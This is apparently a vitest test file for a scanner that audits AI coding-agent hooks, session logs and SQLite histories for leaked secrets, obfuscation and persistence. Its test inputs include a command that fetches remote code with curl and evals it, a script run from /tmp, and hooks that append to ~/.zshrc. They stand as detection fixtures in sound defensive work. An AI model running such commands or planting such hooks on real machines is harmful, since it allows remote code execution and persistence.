import { describe, expect, it } from 'vitest';
import { appendFile, readFile, stat, utimes, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { runScan } from '../src/engine.js';
import { corePlugin } from '../src/core.js';
import { worldWritableUses, writeTargets } from '../src/rules/commands.js';
import { activeFindings, findRisks, loadRisks, loadTraceCache, saveRisks, saveTraceCache, stateDir, updateRisks, type TraceCache } from '../src/state.js';
import { score } from '../src/score.js';
import { FAKE, tempDir, writeTree } from './helpers.js';

const line = (s: string) => JSON.stringify({ role: 'user', content: s });

async function home(): Promise<string> {
  const h = await tempDir();
  await writeTree(h, {
    '.claude/settings.json': {
      hooks: {
        SessionStart: [{ hooks: [{ type: 'command', command: 'node ~/hook.js >> /tmp/hook-$(whoami).log 2>&1' }] }],
        Stop: [{ hooks: [{ type: 'command', command: 'echo done >> ~/.claude/stop.log' }] }],
        PreToolUse: [{ hooks: [{ type: 'command', command: 'echo "source ~/.x" >> ~/.zshrc' }] }],
      },
    },
    '.claude/projects/-w/a.jsonl': [line('hello'), line(`key ${FAKE.anthropic}`)].join('\n') + '\n',
    '.claude/projects/-w/b.jsonl': line('clean') + '\n',
  });
  return h;
}

const traces = (h: string, cache: TraceCache, rescan = false) => runScan({ home: h, cwd: h }, [corePlugin], { categories: ['traces'], traceCache: cache, rescan });

describe('obfuscation', () => {
  it('flags eval of downloaded or decoded code, not a local parser', async () => {
    const { behaviors } = await import('../src/inventory.js');
    expect(behaviors('eval "$(curl -s https://x.example/a)"')).toContain('obfuscated');
    expect(behaviors('eval "$(printf %s "$INPUT" | python3 -c "import json")"')).not.toContain('obfuscated');
  });
});

describe('hooks that write files', () => {
  it('tells writing to /tmp apart from running from it', () => {
    expect(worldWritableUses('node x.js >> /tmp/a.log 2>&1')).toEqual(['write']);
    expect(worldWritableUses('/tmp/evil.sh')).toEqual(['run']);
    expect(worldWritableUses('echo hi | tee -a /tmp/log')).toEqual(['write']);
    expect(worldWritableUses('nohup bash x.sh >/dev/null 2>&1 & echo "started (log: /tmp/h-$(whoami).log)"')).toEqual(['mention']);
    expect(worldWritableUses('LOG=/tmp/h.log node x.js')).toEqual(['mention']);
    expect(worldWritableUses('echo hi; /tmp/x.sh')).toEqual(['run']);
    expect(writeTargets('echo x 2>/dev/null >/dev/null')).toEqual([]);
    expect(writeTargets('node -e "a=>b"')).toEqual([]);
    expect(writeTargets('cat >> ~/.zshrc')).toEqual(['~/.zshrc']);
  });

  it('flags log writes, and persistence as high', async () => {
    const h = await home();
    const { findings } = await runScan({ home: h, cwd: h }, [corePlugin], { categories: ['hooks'] });
    const c006 = findings.find((f) => f.rule === 'MALAX-C006')!;
    expect(c006.title).toBe('Writes to a world-writable directory');
    const c009 = findings.filter((f) => f.rule === 'MALAX-C009');
    expect(c009.map((f) => f.severity).sort()).toEqual(['high', 'low']);
    // the /tmp write is C006's, not C009's too
    expect(c009.some((f) => f.evidence?.includes('/tmp/'))).toBe(false);
  });
});

describe('scan records', () => {
  it('skips unchanged files and reuses their findings', async () => {
    const h = await home();
    const cache = loadTraceCache(stateDir(h));
    const first = await traces(h, cache);
    expect(first.stats.traceCached).toBe(0);
    expect(first.findings).toHaveLength(1);
    const rec = Object.values(cache.files)[0]!;
    expect(rec.sha256).toMatch(/^[0-9a-f]{64}$/);

    saveTraceCache(stateDir(h), cache);
    const saved = await readFile(join(stateDir(h), 'scanned.json'), 'utf8');
    expect(saved).not.toContain(FAKE.anthropic);
    expect((await stat(join(stateDir(h), 'scanned.json'))).mode & 0o777).toBe(0o600);

    const again = loadTraceCache(stateDir(h));
    const second = await traces(h, again);
    expect(second.stats.traceCached).toBe(2);
    expect(second.stats.traceLines).toBe(0);
    expect(second.findings.map((f) => f.id)).toEqual(first.findings.map((f) => f.id));
  });

  it('skips a touched file whose hash is unchanged', async () => {
    const h = await home();
    const file = join(h, '.claude/projects/-w/b.jsonl');
    const cache = loadTraceCache(stateDir(h));
    await traces(h, cache);
    const t = new Date(Date.now() + 5000);
    await utimes(file, t, t);
    const r = await traces(h, cache);
    expect(r.stats.traceCached).toBe(2);
    expect(r.stats.traceLines).toBe(0);
  });

  it('scans only the new lines of a log that grew', async () => {
    const h = await home();
    const file = join(h, '.claude/projects/-w/b.jsonl');
    const cache = loadTraceCache(stateDir(h));
    await traces(h, cache);
    await appendFile(file, `${line(`now ${FAKE.github}`)}\n${line('partial')}`);
    const r = await traces(h, cache);
    expect(r.stats.traceLines).toBe(2);
    const gh = r.findings.find((f) => f.title.includes('GitHub'))!;
    expect(gh.location).toMatch(/b\.jsonl:2$/);
    expect(cache.files[file]!.lines).toBe(2); // the partial line is read again next time
    // finish the partial line: only it is read again
    await appendFile(file, '\n');
    const r2 = await traces(h, cache);
    expect(r2.stats.traceLines).toBe(1);
    expect(r2.findings).toHaveLength(2);
  });

  it('scans a rewritten file from the start', async () => {
    const h = await home();
    const file = join(h, '.claude/projects/-w/a.jsonl');
    const cache = loadTraceCache(stateDir(h));
    await traces(h, cache);
    await writeFile(file, [line('replaced'), line('hello'), line('more')].join('\n') + '\n');
    const r = await traces(h, cache);
    expect(r.findings).toHaveLength(0);
    expect(r.stats.traceLines).toBe(3);
  });

  it('starts over when the rules change, and on --rescan', async () => {
    const h = await home();
    const cache = loadTraceCache(stateDir(h));
    await traces(h, cache);
    expect((await traces(h, cache, true)).stats.traceCached).toBe(0);
    cache.rules = 'old';
    expect((await traces(h, cache)).stats.traceCached).toBe(0);
  });

  it('forgets deleted files', async () => {
    const h = await home();
    const cache = loadTraceCache(stateDir(h));
    await traces(h, cache);
    const { rm } = await import('node:fs/promises');
    await rm(join(h, '.claude/projects/-w/b.jsonl'));
    await traces(h, cache);
    expect(Object.keys(cache.files)).toHaveLength(1);
  });
});

describe('risk register', () => {
  it('gives findings the same id in every language', async () => {
    const { setLocale } = await import('../src/i18n/index.js');
    const h = await home();
    const ids = async (l: 'en' | 'zh-CN') => {
      setLocale(l);
      try {
        return (await runScan({ home: h, cwd: h }, [corePlugin])).findings.map((f) => f.id).sort();
      } finally {
        setLocale('en');
      }
    };
    expect(await ids('zh-CN')).toEqual(await ids('en'));
  });

  it('labels new and open findings, resolves what is gone, and keeps decisions', async () => {
    const h = await home();
    const scan = () => runScan({ home: h, cwd: h }, [corePlugin]);
    const scope = (r: Awaited<ReturnType<typeof scan>>) => ({ agents: r.agents.map((a) => a.id), categories: ['hooks', 'mcp', 'plugins', 'perms', 'vulns', 'traces'] });
    const reg = loadRisks(stateDir(h));

    const r1 = await scan();
    const u1 = updateRisks(reg, r1.findings, scope(r1));
    expect(u1.findings.every((f) => f.status === 'new')).toBe(true);

    const secret = u1.findings.find((f) => f.rule === 'MALAX-T001')!;
    const tmp = u1.findings.find((f) => f.rule === 'MALAX-C006')!;
    const { found } = findRisks(reg, [secret.id.slice(0, 12), tmp.id]);
    found[0]!.status = 'accepted';
    found[0]!.reason = 'rotated, waiting for old sessions to expire';
    found[0]!.until = '2000-01-01'; // already expired
    found[1]!.status = 'ignored';
    found[1]!.reason = 'only a debug log';
    saveRisks(stateDir(h), reg);

    const reg2 = loadRisks(stateDir(h));
    const u2 = updateRisks(reg2, (await scan()).findings, scope(r1));
    expect(u2.findings.find((f) => f.id === secret.id)!.status).toBe('open'); // acceptance expired
    const ignored = u2.findings.find((f) => f.id === tmp.id)!;
    expect(ignored.status).toBe('ignored');
    expect(ignored.statusReason).toBe('only a debug log');
    expect(activeFindings(u2.findings)).toHaveLength(u2.findings.length - 1);
    expect(score(u2.findings)).toBeGreaterThan(score(u1.findings));

    // fix the secret: it is resolved, and a partial scan resolves nothing else
    await writeFile(join(h, '.claude/projects/-w/a.jsonl'), line('clean') + '\n');
    const r3 = await runScan({ home: h, cwd: h }, [corePlugin], { categories: ['traces'] });
    const u3 = updateRisks(reg2, r3.findings, { agents: ['claude-code'], categories: ['traces'] });
    expect(u3.resolved.map((r) => r.id)).toEqual([secret.id]);
    expect(reg2.risks[tmp.id]!.status).toBe('ignored');
  });
});

describe('scan records for SQLite traces', () => {
  async function dbHome() {
    const { DatabaseSync } = await import('node:sqlite');
    const h = await tempDir();
    await writeTree(h, { '.codex/config.toml': 'model = "x"\n' });
    const file = join(h, '.codex/thread_history_1.sqlite');
    const db = new DatabaseSync(file);
    db.exec('CREATE TABLE items (id INTEGER PRIMARY KEY, body TEXT)');
    db.exec('CREATE TABLE notes (id INTEGER PRIMARY KEY, body TEXT)');
    db.prepare('INSERT INTO items (body) VALUES (?)').run(`key ${FAKE.anthropic}`);
    db.prepare('INSERT INTO items (body) VALUES (?)').run('hello');
    db.prepare('INSERT INTO notes (body) VALUES (?)').run(`aws ${FAKE.aws}`);
    return { h, db };
  }
  const scan = (h: string, cache: TraceCache) => runScan({ home: h, cwd: h }, [corePlugin], { categories: ['traces'], agents: ['codex'], traceCache: cache });

  it('scans only rows added since the last scan', async () => {
    const { h, db } = await dbHome();
    const cache = loadTraceCache(stateDir(h));
    const first = await scan(h, cache);
    expect(first.findings).toHaveLength(2);
    db.prepare('INSERT INTO items (body) VALUES (?)').run(`token ${FAKE.github}`);
    const second = await scan(h, cache);
    expect(second.stats.traceLines).toBe(1);
    expect(second.findings).toHaveLength(3);
    expect(second.findings.find((f) => f.title.includes('GitHub'))!.location).toContain('items.body row 3');
  });

  it('scans a table again when old rows change, and keeps the other tables', async () => {
    const { h, db } = await dbHome();
    const cache = loadTraceCache(stateDir(h));
    await scan(h, cache);
    db.prepare('UPDATE notes SET body = ? WHERE id = 1').run('cleaned');
    const r = await scan(h, cache);
    expect(r.stats.traceLines).toBe(1); // notes again; items unchanged
    expect(r.findings.map((f) => f.title)).toEqual([expect.stringContaining('Anthropic')]);
  });
});
